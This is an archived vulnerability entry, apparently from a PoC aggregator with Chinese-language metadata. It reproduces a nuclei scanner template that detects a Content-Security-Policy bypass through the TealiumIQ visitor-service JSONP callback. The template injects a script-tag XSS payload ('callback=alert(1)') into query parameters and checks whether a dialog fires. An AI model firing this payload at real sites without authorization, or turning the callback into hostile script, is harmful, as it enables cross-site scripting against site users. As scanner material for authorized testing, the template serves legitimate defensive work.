---
title: 'tealiumiq-visitor-service-csp-bypass: Content-Security-Policy Bypass - TealiumIQ Visitor Service'
cve: ''
severity: 中危
type: ''
vendor: ''
product: tealiumiq visitor service
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/tealiumiq-visitor-service-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/bhZJRFFYoLD771KQtOxFtBsPsXgIHR9C3juPTROB-KJVWgemcru-cH2NKnpaGo0I9Bju5ASRjylbtuclz7dBEBa2oEUFB9QpQt9u6ssci4m1Ux24K9XsRFR51U8HluNAlTYgZSx8yQ
references:
- https://s4e.io/tools/tealiumiq-visitor-service-content-security-policy-bypass-scanner
- https://docs.tealium.com/server-side/administration/tealium-content-security-policies-reference-guide/
- https://docs.tealium.com/client-side-tags/tealium-collect-tag/
---

# tealiumiq-visitor-service-csp-bypass: Content-Security-Policy Bypass - TealiumIQ Visitor Service

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bhZJRFFYoLD771KQtOxFtBsPsXgIHR9C3juPTROB-KJVWgemcru-cH2NKnpaGo0I9Bju5ASRjylbtuclz7dBEBa2oEUFB9QpQt9u6ssci4m1Ux24K9XsRFR51U8HluNAlTYgZSx8yQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：tealiumiq visitor service
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: tealiumiq-visitor-service-csp-bypass

info:
  name: Content-Security-Policy Bypass - TealiumIQ Visitor Service
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,tealiumiq-visitor-service,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "tealiumiq.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: tealiumiq_visitor_service_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://visitor-service.tealiumiq.com/northwesternmutual/main/q?callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "tealiumiq_visitor_service_csp_xss == true"
# digest: 4b0a00483046022100ffbe8bc86c5339494447eac611a869cdd7e9ea3059fbae91fad4af227eff0af80221009e4fa2d55c78736e3931261402b6ca2fe85261c068d1e28162b7fe8303cc89f3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tealiumiq-visitor-service-csp-bypass-content-security-policy-bypass-tealiumiq-visitor-serv.yaml`](../../pocs/2025/2025_tealiumiq-visitor-service-csp-bypass-content-security-policy-bypass-tealiumiq-visitor-serv.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/tealiumiq-visitor-service-csp-bypass.yaml
- https://s4e.io/tools/tealiumiq-visitor-service-content-security-policy-bypass-scanner
- https://docs.tealium.com/server-side/administration/tealium-content-security-policies-reference-guide/
- https://docs.tealium.com/client-side-tags/tealium-collect-tag/
